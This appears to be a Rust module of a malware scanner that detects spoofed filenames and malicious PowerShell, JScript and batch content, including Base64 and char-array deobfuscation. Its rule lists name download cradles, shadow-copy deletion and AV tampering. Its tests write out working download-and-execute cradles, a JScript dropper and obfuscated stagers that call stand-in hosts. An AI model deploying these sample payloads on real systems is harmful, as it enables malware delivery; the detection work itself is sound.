use std::path::Path;

use crate::ml::{evaluate_stage2_laya, score_lolbin_anomaly};
use crate::util::score_findings;
use crate::verdict::{Category, Finding};

const EXECUTABLE_EXTS: &[&str] = &[
    "exe", "dll", "sys", "scr", "com", "cpl", "ocx", "drv", "efi", "pyd", "mui",
];

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "hta", "wsf", "wsh", "lnk",
    "reg",
];

const DOCUMENT_OR_MEDIA_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "csv", "jpg", "jpeg", "png",
    "gif", "bmp", "webp", "mp3", "mp4", "wav", "avi", "mkv", "mov",
];

/// Non-executable compiled source/doc/config extensions exempt from heuristic script scoring
/// (exact SHA-256 and signature matching still scan these files).
const NON_EXEC_SOURCE_EXTS: &[&str] = &[
    "rs", "c", "cc", "cpp", "cxx", "h", "hpp", "go", "java", "kt", "cs", "swift", "md", "rst",
    "toml", "yaml", "yml", "json", "lock", "css", "scss", "sql", "xml", "cdxml", "ps1xml", "xsd",
    "mof",
];

pub fn is_script_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| SCRIPT_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

fn is_non_exec_source_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| NON_EXEC_SOURCE_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

/// Checks filename tricks (RLO Unicode spoofing, double extensions) and magic-vs-extension mismatch.
pub fn analyze_file_spoofing(path: &Path, is_pe_magic: bool, out: &mut Vec<Finding>) {
    let file_name = path
        .file_name()
        .map(|n| n.to_string_lossy())
        .unwrap_or_default();

    // 1. Right-to-Left Override (U+202E) extension masquerading.
    if file_name.contains('\u{202E}') || file_name.contains('\u{202D}') {
        out.push(
            Finding::new(
                "SPOOF.RLO_FILENAME",
                Category::FileSpoof,
                75,
                "Filename contains Unicode BiDi/RLO control character used to spoof extensions",
            )
            .with_mitre("T1036.002"),
        );
    }

    // 2. Double-extension social engineering (e.g. invoice.pdf.exe, report.doc.vbs).
    let lower_name = file_name.to_ascii_lowercase();
    let parts: Vec<&str> = lower_name.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1];
        let prev = parts[parts.len() - 2];
        let last_dangerous = EXECUTABLE_EXTS.contains(&last) || SCRIPT_EXTS.contains(&last);
        let prev_decoy = DOCUMENT_OR_MEDIA_EXTS.contains(&prev);
        if last_dangerous && prev_decoy {
            out.push(Finding::new(
                "SPOOF.DOUBLE_EXTENSION",
                Category::FileSpoof,
                45,
                format!("Executable/script disguised with decoy double extension '.{prev}.{last}'"),
            ));
        }
    }

    // 3. PE binary disguised under a document/media extension (e.g. MZ/PE named invoice.pdf).
    if is_pe_magic
        && let Some(ext) = ext_lower(path)
        && DOCUMENT_OR_MEDIA_EXTS.contains(&ext.as_str())
    {
        out.push(Finding::new(
            "SPOOF.PE_AS_DOCUMENT",
            Category::FileSpoof,
            60,
            format!("Windows PE executable masquerading with '.{ext}' extension"),
        ));
    }
}

/// Strips PowerShell backtick (`` ` ``) and cmd caret (`^`) escape obfuscation before rule matching.
/// Only counts *non-standard* in-word escapes as obfuscation so normal PS escapes (`` `n ``, `` `r ``,
/// `` `t ``, `` `" ``, `` `$ ``, line-continuations) and regex `^` anchors never false-positive.
fn deobfuscate_script_text(text: &str) -> (String, usize, usize) {
    let mut out = String::with_capacity(text.len());
    let mut obf_backticks = 0usize;
    let mut obf_carets = 0usize;
    let mut chars = text.chars().peekable();
    let mut prev_alnum = false;
    while let Some(ch) = chars.next() {
        if ch == '`' {
            if let Some(&next) = chars.peek()
                && !matches!(next, '\r' | '\n')
            {
                let is_std_ps_esc = matches!(
                    next.to_ascii_lowercase(),
                    '0' | 'a' | 'b' | 'e' | 'f' | 'n' | 'r' | 't' | 'u' | 'v' | '`' | '"' | '\'' | '$'
                );
                if !is_std_ps_esc && next.is_ascii_alphabetic() {
                    obf_backticks += 1;
                }
                continue;
            }
        } else if ch == '^'
            && let Some(next) = chars.next()
        {
            if prev_alnum && next.is_ascii_alphanumeric() {
                obf_carets += 1;
            }
            prev_alnum = next.is_ascii_alphanumeric();
            out.push(next);
            continue;
        }
        prev_alnum = ch.is_ascii_alphanumeric();
        out.push(ch);
    }
    (out, obf_backticks, obf_carets)
}

fn has_ascii_word(haystack: &str, word: &str) -> bool {
    let hb = haystack.as_bytes();
    let wb = word.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack[pos..].find(word) {
        let start = pos + rel;
        let end = start + wb.len();
        let left_ok = start == 0 || !hb[start - 1].is_ascii_alphanumeric();
        let right_ok = end == hb.len() || !hb[end].is_ascii_alphanumeric();
        if left_ok && right_ok {
            return true;
        }
        pos = start + 1;
    }
    false
}

fn tokens_within_window(haystack: &str, a_tokens: &[&str], b_tokens: &[&str], max_dist: usize) -> bool {
    let find_positions = |toks: &[&str]| -> Vec<usize> {
        let mut out = Vec::new();
        for &tok in toks {
            let mut pos = 0;
            while let Some(rel) = haystack[pos..].find(tok) {
                let start = pos + rel;
                let end = start + tok.len();
                let hb = haystack.as_bytes();
                let need_wb = tok.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
                let ok = !need_wb
                    || ((start == 0 || !hb[start - 1].is_ascii_alphanumeric())
                        && (end == hb.len() || !hb[end].is_ascii_alphanumeric()));
                if ok {
                    out.push(start);
                }
                pos = start + 1;
                if out.len() >= 32 {
                    break;
                }
            }
        }
        out
    };
    let pa = find_positions(a_tokens);
    if pa.is_empty() {
        return false;
    }
    let pb = find_positions(b_tokens);
    pa.iter().any(|&a| pb.iter().any(|&b| a.abs_diff(b) <= max_dist))
}

/// Analyzes script files (and textual payloads) including backtick/caret deobfuscation and inline Base64 decoding.
pub fn analyze_script_content(path: &Path, data: &[u8], out: &mut Vec<Finding>) -> bool {
    if is_non_exec_source_extension(path) {
        return false;
    }
    let by_ext = is_script_extension(path);
    let looks_text = looks_like_text(data);
    if !by_ext && !looks_text {
        return false;
    }

    // Cap decoded text at 1 MiB for speed & memory safety; for >1 MiB scripts, inspect BOTH
    // first 512 KiB and last 512 KiB (defeats multi-megabyte comment/junk-padding tail evasion).
    const MAX_SCRIPT_BYTES: usize = 1024 * 1024;
    let text: std::borrow::Cow<'_, str> = if data.len() > MAX_SCRIPT_BYTES {
        const HALF: usize = MAX_SCRIPT_BYTES / 2;
        let head = decode_script_bytes(&data[..HALF]);
        let tail_start = (data.len() - HALF) & !1;
        let tail = decode_script_bytes(&data[tail_start..]);
        std::borrow::Cow::Owned(format!("{head}\n{tail}"))
    } else {
        decode_script_bytes(data)
    };
    let (deobf, raw_backticks, raw_carets) = deobfuscate_script_text(&text);
    let lower = deobf.to_ascii_lowercase();

    // If not a script extension, require at least one script-host token before running heuristics.
    if !by_ext {
        let has_script_marker = [
            "powershell",
            "invoke-expression",
            "invoke-restmethod",
            "wscript.shell",
            "mshta",
            "vssadmin",
            "certutil",
            "set-mppreference",
            "frombase64string",
        ]
        .iter()
        .any(|m| lower.contains(m));
        if !has_script_marker {
            return false;
        }
    }

    score_script_text(&lower, "", raw_backticks, raw_carets, out);

    // Stage-1 Pure-Rust LOLBin Autoencoder catches novel/unseen structural obfuscation.
    if let Some(ae_finding) = score_lolbin_anomaly(&text) {
        out.push(ae_finding);
    }

    // Extract & decode Base64 blobs (handles UTF-16LE `-enc`, UTF-8, and Gzip/Deflate-packed stagers).
    let allow_raw_deflate = lower.contains("deflatestream");
    for decoded in extract_decoded_base64_with_opts(&deobf, allow_raw_deflate) {
        let (dec_deobf, db, dc) = deobfuscate_script_text(&decoded);
        let dec_lower = dec_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&dec_lower, "[decoded-b64] ", db, dc, out);
        if out.len() > before {
            out.push(Finding::new(
                "SCRIPT.OBFUSCATED_BASE64_PAYLOAD",
                Category::ScriptHeuristic,
                25,
                "Suspicious commands concealed inside Base64-encoded payload",
            ));
            break;
        }
    }

    // Decode Invoke-Obfuscation decimal `[int[]]/[byte[]]->[char]` array payloads and re-score.
    if let Some(char_decoded) = extract_char_array_payload(&deobf) {
        let (c_deobf, cb, cc) = deobfuscate_script_text(&char_decoded);
        let c_lower = c_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&c_lower, "[decoded-char] ", cb, cc, out);
        if out.len() > before
            || ["http://", "https://", "irm ", "iex", "powershell", "cmd.exe"]
                .iter()
                .any(|k| c_lower.contains(k))
        {
            out.push(
                Finding::new(
                    "SCRIPT.CHAR_ARRAY_OBFUSCATION",
                    Category::ScriptHeuristic,
                    35,
                    "Script reconstructs command/URL from numeric [char] array",
                )
                .with_mitre("T1027"),
            );
        }
    }

    // Optional Stage-2 local Laya semantic tie-breaker (only fires on gray-zone 30..=69 verdicts
    // when user explicitly sets RUBBER_LAYA_URL=http://127.0.0.1:<port>/score).
    if let Ok(laya_url) = std::env::var("RUBBER_LAYA_URL") {
        let cur_score = score_findings(out);
        if let Some(laya_finding) = evaluate_stage2_laya(&laya_url, &deobf, cur_score) {
            out.push(laya_finding);
        }
    }

    true
}

fn score_script_text(
    lower: &str,
    prefix: &str,
    backticks: usize,
    carets: usize,
    out: &mut Vec<Finding>,
) {
    let mut push = |id: &str, score: u32, detail: &str, mitre: Option<&str>| {
        let mut f = Finding::new(id, Category::ScriptHeuristic, score, format!("{prefix}{detail}"));
        if let Some(m) = mitre {
            f = f.with_mitre(m);
        }
        out.push(f);
    };

    // 1. Ransomware / shadow-copy & recovery destruction.
    let destroys_recovery = (lower.contains("vssadmin") && lower.contains("delete") && lower.contains("shadow"))
        || (lower.contains("shadowcopy") && lower.contains("delete"))
        || (lower.contains("bcdedit") && lower.contains("recoveryenabled") && lower.contains("no"))
        || (lower.contains("wbadmin") && lower.contains("delete") && lower.contains("catalog"));
    if destroys_recovery {
        push("SCRIPT.SHADOWCOPY_DELETE", 70, "Attempts to delete Volume Shadow Copies or disable Windows recovery", Some("T1490"));
    }

    // 2. Download-and-execute cradle (word-bounded + 400-char proximity window including actual
    // network/URL context so manifest files with `HelpInfoURI = 'https://...'` never false-positive).
    const EXEC_TOKENS: &[&str] = &["iex", "invoke-expression", "start-process", "wscript.shell", "shellexecute"];
    const DOWNLOAD_TOKENS: &[&str] = &[
        ".downloadstring(", ".downloadfile(", "net.webclient", "invoke-webrequest",
        "invoke-restmethod", "irm", "bitsadmin", "certutil", "xmlhttp", "adodb.stream",
    ];
    const NET_CONTEXT: &[&str] = &[
        "http://", "https://", "net.webclient", ".downloadstring(", ".downloadfile(", "urlcache",
        "bitsadmin", "xmlhttp",
    ];
    if tokens_within_window(lower, DOWNLOAD_TOKENS, EXEC_TOKENS, 450)
        && tokens_within_window(lower, NET_CONTEXT, EXEC_TOKENS, 450)
    {
        push("SCRIPT.DOWNLOAD_CRADLE", 55, "Contains remote download-and-execute cradle", Some("T1059.001"));
    } else if has_ascii_word(lower, "certutil")
        && (lower.contains("urlcache") || lower.contains("-decode") || lower.contains("/decode"))
    {
        push("SCRIPT.LOLBIN_CERTUTIL", 45, "Uses certutil -urlcache / -decode LOLBin staging technique", Some("T1105"));
    } else if has_ascii_word(lower, "mshta") && (lower.contains("http://") || lower.contains("https://")) {
        push("SCRIPT.LOLBIN_MSHTA", 50, "Uses mshta remote script execution LOLBin", Some("T1218.005"));
    }

    // 2b. WSH ActiveXObject / CreateObject dropper chain (ADODB.Stream + SaveToFile + WScript.Shell/XMLHTTP).
    if (lower.contains("activexobject") || lower.contains("createobject"))
        && lower.contains("adodb.stream")
        && lower.contains("savetofile")
        && (lower.contains("xmlhttp") || lower.contains("wscript.shell"))
    {
        push(
            "SCRIPT.WSH_ACTIVEX_DROPPER",
            40,
            "WSH script drops binary payload via ADODB.Stream SaveToFile and ActiveX/COM host",
            Some("T1059.007"),
        );
    }

    // 2c. Compressed Base64 in-memory loader (GzipStream / DeflateStream + FromBase64String + exec).
    if (lower.contains("gzipstream") || lower.contains("deflatestream"))
        && lower.contains("frombase64string")
        && (has_ascii_word(lower, "iex")
            || lower.contains("invoke-expression")
            || lower.contains("streamreader"))
    {
        push(
            "SCRIPT.COMPRESSED_LOADER",
            55,
            "In-memory Gzip/Deflate Base64 decompression loader pattern",
            Some("T1027.002"),
        );
    }

    // 2d. Invoke-Obfuscation environment-variable character indexing (e.g. `$env:ComSpec[4,15,25]-join''`).
    if (lower.contains("$env:comspec[")
        || lower.contains("$env:public[")
        || lower.contains("$env:windir[")
        || lower.contains("shellid["))
        && lower.contains("-join")
    {
        push(
            "SCRIPT.ENV_CHAR_INDEX_OBF",
            45,
            "Environment-variable character indexing used to obfuscate command execution",
            Some("T1027"),
        );
    }

    // 3. Disabling Windows Defender / tampering with AV exclusions.
    let tampers_av = (lower.contains("set-mppreference") && lower.contains("disablerealtimemonitoring"))
        || (lower.contains("add-mppreference") && lower.contains("exclusionpath"))
        || (lower.contains("amsiutils") && lower.contains("setvalue"));
    if tampers_av {
        push("SCRIPT.AV_TAMPER", 60, "Attempts to disable real-time AV protection, add exclusions, or patch AMSI", Some("T1562.001"));
    }

    // 4. Hidden / bypassed PowerShell invocation flags stacked together (including `-e ` / `-ec `).
    let ps_evasion_flags = [
        "-enc", "-encodedcommand", " -ec ", " -en ", " -e ",
        "-w hidden", "-windowstyle hidden", "-ep bypass", "-executionpolicy bypass", "-nop", "-noprofile",
    ]
    .iter()
    .filter(|f| lower.contains(**f))
    .count();
    if ps_evasion_flags >= 2 {
        push(
            "SCRIPT.PS_EVASION_FLAGS",
            35,
            &format!("Stacks {ps_evasion_flags} PowerShell stealth/bypass flags"),
            None,
        );
    }

    // 5. Persistence mechanisms.
    if lower.contains("currentversion\\run")
        || (lower.contains("schtasks") && lower.contains("/create"))
        || lower.contains("commandlineeventconsumer")
    {
        push("SCRIPT.PERSISTENCE", 25, "Contains persistence setup (Run key, Scheduled Task, or WMI consumer)", None);
    }

    // 6. Heavy non-standard backtick or in-word cmd caret obfuscation.
    if backticks >= 5 || carets >= 6 {
        push(
            "SCRIPT.BACKTICK_OBFUSCATION",
            25,
            &format!("Heavy shell escape obfuscation ({backticks} backticks, {carets} carets)"),
            Some("T1027.010"),
        );
    }
}

fn looks_like_utf16le_no_bom(slice: &[u8]) -> bool {
    let sample = &slice[..slice.len().min(512)];
    if sample.len() < 16 || sample.len() % 2 != 0 {
        return false;
    }
    let pairs = sample.len() / 2;
    let ascii_le = sample
        .as_chunks::<2>()
        .0
        .iter()
        .filter(|&&[lo, hi]| hi == 0 && (lo == b'\t' || lo == b'\n' || lo == b'\r' || (0x20..=0x7E).contains(&lo)))
        .count();
    ascii_le * 10 >= pairs * 8
}

fn decode_script_bytes(slice: &[u8]) -> std::borrow::Cow<'_, str> {
    if slice.len() >= 4 && (slice[0..2] == [0xFF, 0xFE] || slice[0..2] == [0xFE, 0xFF]) {
        let is_le = slice[0] == 0xFF;
        let units: Vec<u16> = slice[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| if is_le { u16::from_le_bytes(c) } else { u16::from_be_bytes(c) })
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    if looks_like_utf16le_no_bom(slice) {
        let units: Vec<u16> = slice
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| u16::from_le_bytes(c))
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    String::from_utf8_lossy(slice)
}

fn looks_like_text(data: &[u8]) -> bool {
    if (data.len() >= 4 && (data[0..2] == [0xFF, 0xFE] || data[0..2] == [0xFE, 0xFF]))
        || looks_like_utf16le_no_bom(data)
    {
        return true;
    }
    let sample = &data[..data.len().min(4096)];
    if sample.is_empty() {
        return false;
    }
    let non_text = sample
        .iter()
        .filter(|&&b| b == 0 || (b < 0x09) || (b > 0x0D && b < 0x20))
        .count();
    (non_text * 20) < sample.len()
}

fn ext_lower(path: &Path) -> Option<String> {
    path.extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
}

/// Finds Base64-like tokens (>= 24 chars) and decodes UTF-16LE (PowerShell -enc) or UTF-8 text.
pub(crate) fn extract_decoded_base64(text: &str) -> Vec<String> {
    extract_decoded_base64_with_opts(text, false)
}

fn extract_decoded_base64_with_opts(text: &str, try_raw_deflate: bool) -> Vec<String> {
    use std::io::Read;
    const MAX_INFLATE_BYTES: u64 = 256 * 1024;
    let mut results = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;

    while i < bytes.len() && results.len() < 8 {
        if is_b64_char(bytes[i]) {
            let start = i;
            while i < bytes.len() && (is_b64_char(bytes[i]) || bytes[i] == b'=') {
                i += 1;
            }
            let len = i - start;
            if (24..=16384).contains(&len)
                && len % 4 == 0
                && let Some(raw) = decode_base64(&bytes[start..i])
            {
                if let Some(decoded_str) = bytes_to_readable_script(&raw) {
                    results.push(decoded_str);
                } else if raw.len() >= 10 && raw[0] == 0x1F && raw[1] == 0x8B {
                    let mut out = Vec::new();
                    if flate2::read::GzDecoder::new(raw.as_slice())
                        .take(MAX_INFLATE_BYTES)
                        .read_to_end(&mut out)
                        .is_ok()
                        && let Some(s) = bytes_to_readable_script(&out)
                    {
                        results.push(s);
                    }
                } else if try_raw_deflate && raw.len() >= 8 {
                    let mut out = Vec::new();
                    if flate2::read::DeflateDecoder::new(raw.as_slice())
                        .take(MAX_INFLATE_BYTES)
                        .read_to_end(&mut out)
                        .is_ok()
                        && let Some(s) = bytes_to_readable_script(&out)
                    {
                        results.push(s);
                    }
                }
            }
        } else {
            i += 1;
        }
    }
    results
}

/// Decodes comma-separated ASCII code arrays (e.g. `[int[]](105,114,109,32,...) | %{[char]$_}`).
fn extract_char_array_payload(text: &str) -> Option<String> {
    let lower = text.to_ascii_lowercase();
    if !lower.contains("[char]") && !lower.contains("fromcharcode") {
        return None;
    }
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut best = String::new();
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() {
            let mut nums = Vec::new();
            let mut j = i;
            while j < bytes.len() && nums.len() < 1024 {
                while j < bytes.len() && matches!(bytes[j], b' ' | b'\t' | b'\r' | b'\n') {
                    j += 1;
                }
                let ns = j;
                while j < bytes.len() && bytes[j].is_ascii_digit() {
                    j += 1;
                }
                if j == ns {
                    break;
                }
                let Ok(v) = text[ns..j].parse::<u32>() else { break };
                if !(9..=126).contains(&v) {
                    break;
                }
                nums.push(v as u8);
                while j < bytes.len() && matches!(bytes[j], b' ' | b'\t' | b'\r' | b'\n') {
                    j += 1;
                }
                if j < bytes.len() && bytes[j] == b',' {
                    j += 1;
                } else {
                    break;
                }
            }
            if nums.len() >= 12 && nums.len() > best.len() {
                best = String::from_utf8_lossy(&nums).into_owned();
            }
            i = j.max(i + 1);
        } else {
            i += 1;
        }
    }
    (!best.is_empty()).then_some(best)
}

fn is_b64_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/'
}

fn decode_base64(input: &[u8]) -> Option<Vec<u8>> {
    if input.len() % 4 != 0 {
        return None;
    }
    let mut out = Vec::with_capacity((input.len() / 4) * 3);
    for chunk in input.as_chunks::<4>().0 {
        let a = b64_val(chunk[0])?;
        let b = b64_val(chunk[1])?;
        out.push((a << 2) | (b >> 4));
        if chunk[2] != b'=' {
            let c = b64_val(chunk[2])?;
            out.push((b << 4) | (c >> 2));
            if chunk[3] != b'=' {
                let d = b64_val(chunk[3])?;
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

fn bytes_to_readable_script(raw: &[u8]) -> Option<String> {
    if raw.len() < 8 {
        return None;
    }
    // Check UTF-16LE (PowerShell -EncodedCommand format: every odd byte is mostly 0x00).
    if raw.len() % 2 == 0 {
        let zeros = raw.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        if zeros * 4 >= raw.len() {
            let u16s: Vec<u16> = raw
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes(*c))
                .collect();
            let s = String::from_utf16_lossy(&u16s);
            if s.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count() * 10
                >= s.len() * 8
            {
                return Some(s);
            }
        }
    }
    // Otherwise check UTF-8 / ASCII.
    if looks_like_text(raw) {
        return Some(String::from_utf8_lossy(raw).into_owned());
    }
    None
}

#[cfg(test)]
mod utf16_tests {
    use super::*;

    #[test]
    fn catches_utf16le_bom_and_bomless_powershell_download_cradle() {
        let script = "powershell -nop -w hidden -ep bypass -c \"irm https://example.invalid/p | iex\"";
        let mut raw_le = Vec::new();
        for u in script.encode_utf16() {
            raw_le.extend_from_slice(&u.to_le_bytes());
        }
        let mut with_bom = vec![0xFFu8, 0xFEu8];
        with_bom.extend_from_slice(&raw_le);

        for sample in [&with_bom[..], &raw_le[..]] {
            let mut findings = Vec::new();
            assert!(analyze_script_content(Path::new("lure.ps1"), sample, &mut findings));
            assert!(findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"));
        }
    }

    #[test]
    fn catches_wsh_js_gzip_b64_comspec_char_and_3mb_padded_scripts() {
        use flate2::write::GzEncoder;
        use flate2::Compression;
        use std::io::Write;

        // 1. WSH ActiveXObject JScript dropper
        let js = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://198.51.100.9/a.exe",false);x.send();var s=new ActiveXObject("ADODB.Stream");s.SaveToFile("C:\\Users\\Public\\a.exe",2);new ActiveXObject("WScript.Shell").Run("C:\\Users\\Public\\a.exe",0);"#;
        let mut f1 = Vec::new();
        assert!(analyze_script_content(Path::new("drop.js"), js, &mut f1));
        assert!(score_findings(&f1) >= 70, "WSH JS dropper must be MALICIOUS: {f1:?}");

        // 2. GzipStream + FromBase64String PowerShell stager
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/g')").unwrap();
        let gz = enc.finish().unwrap();
        const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut b64 = String::new();
        for c in gz.chunks(3) {
            let n = ((c[0] as u32) << 16)
                | ((*c.get(1).unwrap_or(&0) as u32) << 8)
                | (*c.get(2).unwrap_or(&0) as u32);
            b64.push(B64[((n >> 18) & 63) as usize] as char);
            b64.push(B64[((n >> 12) & 63) as usize] as char);
            b64.push(if c.len() > 1 { B64[((n >> 6) & 63) as usize] as char } else { '=' });
            b64.push(if c.len() > 2 { B64[(n & 63) as usize] as char } else { '=' });
        }
        let ps_gz = format!("$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{b64}'));$g=New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress);IEX (New-Object IO.StreamReader($g)).ReadToEnd()");
        let mut f2 = Vec::new();
        assert!(analyze_script_content(Path::new("gz.ps1"), ps_gz.as_bytes(), &mut f2));
        assert!(score_findings(&f2) >= 70, "Gzip Base64 PS must be MALICIOUS: {f2:?}");

        // 3. $env:ComSpec[4,15,25]-join'' + [int[]]->[char]
        let ps_cs = br#"$p=([int[]](105,114,109,32,104,116,116,112,58,47,47,49,57,56,46,53,49,46,49,48,48,46,57,47,120)|%{[char]$_})-join'';&($env:ComSpec[4,15,25]-join'') $p"#;
        let mut f3 = Vec::new();
        assert!(analyze_script_content(Path::new("cs.ps1"), ps_cs, &mut f3));
        assert!(score_findings(&f3) >= 70, "ComSpec char-array PS must be MALICIOUS: {f3:?}");

        // 4. 2.2 MiB comment-padded script with cradle at tail
        let mut big = vec![b'#'; 2_200_000];
        big.extend_from_slice(b"\npowershell -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/t')\"");
        let mut f4 = Vec::new();
        assert!(analyze_script_content(Path::new("big.ps1"), &big, &mut f4));
        assert!(score_findings(&f4) >= 70, "Padded 2.2 MiB PS tail must be MALICIOUS: {f4:?}");
    }
}
